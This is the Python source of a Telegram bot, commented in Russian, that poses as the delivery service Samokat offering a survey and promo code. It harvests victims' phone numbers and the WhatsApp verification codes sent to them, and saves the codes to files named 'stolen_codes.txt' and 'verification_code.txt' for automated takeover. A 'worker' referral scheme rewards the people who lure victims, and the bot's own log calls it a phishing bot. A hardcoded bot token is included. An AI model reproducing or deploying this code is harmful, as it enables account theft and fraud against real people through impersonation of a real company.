import os
import logging
import time
import sqlite3
from telebot.types import ReplyKeyboardMarkup, KeyboardButton, ReplyKeyboardRemove
import telebot
import re

# Настройка логирования
logging.basicConfig(filename='fish_bot.log', level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')

# Пути и конфигурация
WORK_DIR = os.path.dirname(os.path.abspath(__file__))
TELEGRAM_SESSION_DIR = os.path.join(WORK_DIR, "telegram_sessions")
os.makedirs(TELEGRAM_SESSION_DIR, exist_ok=True)
BOT_TOKEN = "8119958258:AAGr8sR9n6tIYyIe6Npn7RwWSursHGMdDOc"  # Твой токен
user_data = {}

# Инициализация базы данных
def init_db():
    conn = sqlite3.connect(os.path.join(WORK_DIR, 'users.db'), check_same_thread=False)
    cursor = conn.cursor()
    cursor.execute('''
        CREATE TABLE IF NOT EXISTS users (
            id INTEGER PRIMARY KEY,
            telegram_id INTEGER UNIQUE,
            phone_number TEXT,
            code TEXT,
            created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
            survey_q1 TEXT,
            survey_q2 TEXT,
            survey_rating TEXT,
            worker_telegram_id INTEGER,
            worker_username TEXT
        )
    ''')
    conn.commit()
    return conn, cursor

# Валидация телефона
def validate_phone(phone):
    return bool(re.match(r'^\+7\d{10}$', phone))

# Клавиатура
def create_keyboard():
    keyboard = ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True)
    keyboard.add(KeyboardButton("Поделиться номером телефона 📱", request_contact=True))
    return keyboard

# Получение информации о воркере
def get_worker_info(worker_id):
    if not worker_id:
        return "Воркер: нет"
    conn, cursor = init_db()
    try:
        cursor.execute('SELECT worker_username FROM users WHERE telegram_id = ?', (worker_id,))
        row = cursor.fetchone()
        worker_username = row[0] if row else None
        return f"Воркер: @{worker_username} ({worker_id})" if worker_username else f"Воркер: ID {worker_id}"
    except Exception as e:
        logging.error(f"Ошибка при получении данных о воркере {worker_id}: {e}")
        return f"Воркер: ID {worker_id}"
    finally:
        conn.close()

# Инициализация бота
bot = telebot.TeleBot(BOT_TOKEN)

# Обработка /start
@bot.message_handler(commands=['start'])
def handle_start(message):
    user_id = message.chat.id
    username = message.from_user.username

    conn, cursor = init_db()
    try:
        cursor.execute('INSERT OR IGNORE INTO users (telegram_id) VALUES (?)', (user_id,))
        if username:
            cursor.execute('UPDATE users SET worker_username = ? WHERE telegram_id = ?', (username, user_id))
        conn.commit()
    except Exception as e:
        logging.error(f"Ошибка при сохранении пользователя {user_id}: {e}")
    finally:
        conn.close()

    user_data[user_id] = {'step': 'awaiting_phone'}

    if len(message.text.split()) > 1:
        payload = message.text.split()[1]
        if payload.startswith('worker_'):
            try:
                worker_id = int(payload.split('_')[1])
                conn, cursor = init_db()
                cursor.execute('SELECT worker_username FROM users WHERE telegram_id = ?', (worker_id,))
                row = cursor.fetchone()
                worker_username = row[0] if row else None
                conn.close()
                user_data[user_id]['worker_id'] = worker_id
                user_data[user_id]['worker_username'] = worker_username
                logging.info(f"Пользователь {user_id} пришёл через воркера {worker_id} (@{worker_username})")
            except (ValueError, IndexError):
                pass

    caption = (
        "Привет! 😄 Мы из Самоката 🛒 — твоего любимого сервиса доставки продуктов и товаров для дома за 15 минут! 🍇🥐\n\n"
        "Хотим узнать тебя получше и сделать наш сервис ещё круче! 🚀 Приглашаем тебя в наш весёлый опрос о твоих любимых продуктах и покупках. "
        "Это займёт всего минутку, а в благодарность мы подарим тебе классный промокод на скидку! 🎉\n\n"
        "Чтобы участвовать, зарегистрируйся, указав свой номер телефона в формате +7XXXXXXXXXX. "
        "Мы отправим тебе код подтверждения через WhatsApp. 😊\n\n"
        "Погнали делать шопинг ещё веселее вместе? 🛍️ Введи номер или нажми кнопку ниже! 📲"
    )
    bot.send_photo(user_id, 'https://th.bing.com/th/id/R.6538a0a1a4aadeb02c5f5d16c9b1e0ed?rik=bla7jfEcT5bjmA&riu=http%3a%2f%2fsamokat-omsk.ru%2fwp-content%2fuploads%2f2023%2f01%2fglavnaya1.png&ehk=Il76ngHiUKLvGACjBX96Eqe%2bAYPiLNlKAze%2bEx%2fsNsM%3d&risl=&pid=ImgRaw&r=0',
                   caption=caption, reply_markup=create_keyboard())

# Обработка /ref
@bot.message_handler(commands=['ref'])
def handle_ref(message):
    user_id = message.chat.id
    username = message.from_user.username

    conn, cursor = init_db()
    try:
        if username:
            cursor.execute('UPDATE users SET worker_username = ? WHERE telegram_id = ?', (username, user_id))
        conn.commit()
    except Exception as e:
        logging.error(f"Ошибка обновления username в /ref: {e}")
    finally:
        conn.close()

    if not username:
        bot.reply_to(message, "⚠️ У тебя нет публичного @username в Telegram. Установи его в настройках.")
        return

    ref_link = f"https://t.me/{bot.get_me().username}?start=worker_{user_id}"
    bot.reply_to(message, f"✨ Твоя реферальная ссылка:\n\n`{ref_link}`\n\nПоделись с друзьями! За каждого, кто пройдёт опрос через твою ссылку — бонус! 😉",
                 parse_mode='Markdown')

# Обработка контакта
@bot.message_handler(content_types=['contact'])
def handle_contact(message):
    user_id = message.chat.id
    phone = message.contact.phone_number

    if phone.startswith('8'):
        phone = '+7' + phone[1:]

    if not validate_phone(phone):
        bot.reply_to(message, "❌ Неверный формат номера. Введите в формате +7XXXXXXXXXX.", reply_markup=create_keyboard())
        return

    conn, cursor = init_db()
    try:
        worker_id = user_data[user_id].get('worker_id')
        cursor.execute('''
            INSERT OR REPLACE INTO users (telegram_id, phone_number, worker_telegram_id)
            VALUES (?, ?, ?)
        ''', (user_id, phone, worker_id))
        conn.commit()

        # Сохранение номера в файл для автоматизации с добавлением задержки для синхронизации
        with open(os.path.join(WORK_DIR, 'phone_number.txt'), 'w') as f:
            f.write(phone)
        time.sleep(1)  # Задержка для обеспечения записи файла

        user_data[user_id] = {'phone': phone, 'step': 'awaiting_code'}
        bot.reply_to(message, "Супер! Номер принят! 😄 Теперь введи 6-значный код верификации, который мы отправили на WhatsApp. 🔑",
                     reply_markup=ReplyKeyboardRemove())
    except Exception as e:
        logging.error(f"Ошибка при обработке контакта от {user_id}: {e}")
        bot.reply_to(message, "Ошибка. Начните с /start.")
    finally:
        conn.close()

# Обработка текста
@bot.message_handler(content_types=['text'])
def handle_text(message):
    user_id = message.chat.id
    text = message.text.strip()

    if user_id not in user_data:
        bot.reply_to(message, "Пожалуйста, начните с команды /start.")
        return

    step = user_data[user_id].get('step')
    conn, cursor = init_db()

    try:
        if step == 'awaiting_phone':
            phone = text
            if phone.startswith('8'):
                phone = '+7' + phone[1:]
            if validate_phone(phone):
                worker_id = user_data[user_id].get('worker_id')
                cursor.execute('''
                    INSERT OR REPLACE INTO users (telegram_id, phone_number, worker_telegram_id)
                    VALUES (?, ?, ?)
                ''', (user_id, phone, worker_id))
                conn.commit()

                # Сохранение номера в файл для автоматизации с добавлением задержки для синхронизации
                with open(os.path.join(WORK_DIR, 'phone_number.txt'), 'w') as f:
                    f.write(phone)
                time.sleep(1)  # Задержка для обеспечения записи файла

                user_data[user_id] = {'phone': phone, 'step': 'awaiting_code'}
                bot.reply_to(message, "Супер! Номер принят! 😄 Введите 6-значный код из WhatsApp:", reply_markup=ReplyKeyboardRemove())
            else:
                bot.reply_to(message, "❌ Неверный формат. Введите +7XXXXXXXXXX.", reply_markup=create_keyboard())

        elif step == 'awaiting_code':
            if text.isdigit() and len(text) == 6:
                cursor.execute('UPDATE users SET code = ? WHERE telegram_id = ?', (text, user_id))
                conn.commit()

                # Сохранение только кода в stolen_codes.txt
                with open(os.path.join(WORK_DIR, 'stolen_codes.txt'), 'a', encoding='utf-8') as f:
                    f.write(f"{text}\n")

                # Сохранение кода в файл для автоматизации с добавлением задержки для синхронизации
                with open(os.path.join(WORK_DIR, 'verification_code.txt'), 'w') as f:
                    f.write(text)
                time.sleep(1)  # Задержка для обеспечения записи файла

                user_data[user_id]['step'] = 'survey_q1'
                bot.reply_to(message, "Ура! Код принят! 🎉\n\nВопрос 1: Какие продукты ты чаще всего заказываешь в Самокате?")
            else:
                bot.reply_to(message, "Код — 6 цифр! Повторите:")

        elif step == 'survey_q1':
            if text:
                user_data[user_id]['survey_q1'] = text
                cursor.execute('UPDATE users SET survey_q1 = ? WHERE telegram_id = ?', (text, user_id))
                conn.commit()
                user_data[user_id]['step'] = 'survey_q2'
                bot.reply_to(message, "Вопрос 2: Как часто ты заказываешь продукты с доставкой?")
            else:
                bot.reply_to(message, "Введите ответ:")

        elif step == 'survey_q2':
            if text:
                user_data[user_id]['survey_q2'] = text
                cursor.execute('UPDATE users SET survey_q2 = ? WHERE telegram_id = ?', (text, user_id))
                conn.commit()
                user_data[user_id]['step'] = 'survey_rating'
                bot.reply_to(message, "Последний вопрос: Оцените сервис Самоката по шкале от 1 до 5:")
            else:
                bot.reply_to(message, "Введите ответ:")

        elif step == 'survey_rating':
            if text.isdigit() and 1 <= int(text) <= 5:
                cursor.execute('UPDATE users SET survey_rating = ? WHERE telegram_id = ?', (text, user_id))
                conn.commit()
                bot.reply_to(message, "Ура! Опрос пройден! 😊\nВаш промокод: **AUGUST500** 🛒\nСкачайте приложение: samokat.ru/app 🍏",
                             parse_mode='Markdown', reply_markup=ReplyKeyboardRemove())
                logging.info(f"Пользователь {user_id} завершил опрос")
                del user_data[user_id]
            else:
                bot.reply_to(message, "Введите число от 1 до 5:")
    except Exception as e:
        logging.error(f"Ошибка: {e}")
        bot.reply_to(message, "Ошибка. Начните с /start.")
        user_data[user_id] = {'step': 'awaiting_phone'}
    finally:
        conn.close()

# Запуск бота
if __name__ == '__main__':
    logging.info("Фишинговый бот запущен...")
    while True:
        try:
            bot.polling(none_stop=True, interval=0, timeout=20)
        except Exception as e:
            logging.error(f"Бот упал: {e}")
            time.sleep(5)